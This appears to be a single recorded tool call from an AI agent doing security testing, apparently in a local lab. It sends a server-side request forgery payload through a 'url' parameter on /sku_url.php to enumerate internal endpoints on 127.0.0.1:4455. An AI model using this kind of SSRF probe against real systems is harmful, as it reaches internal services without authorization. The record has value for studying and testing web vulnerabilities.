# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s返回，枚举根路径文档中列出的3个端点","directly_call_identifier":"ssrf_4455_doc_endpoints","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"concurrent":3,"delay-seconds":0,"https":"auto","max-body-size":8192,"method":"GET","packet":"POST /sku_url.php HTTP/1.1\nHost: 127.0.0.1:8081\nUser-Agent: Mozilla/5.0\nContent-Type: application/x-www-form-urlencoded\nAccept: */*\n\nurl={{PATH}}","paths":"http%3A%2F%2F127.0.0.1%3A4455%2Fsku_transfer\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fsku_validation\nhttp%3A%2F%2F127.0.0.1%3A4455%2Fsku_process","redirect-times":0,"timeout":10}}
```

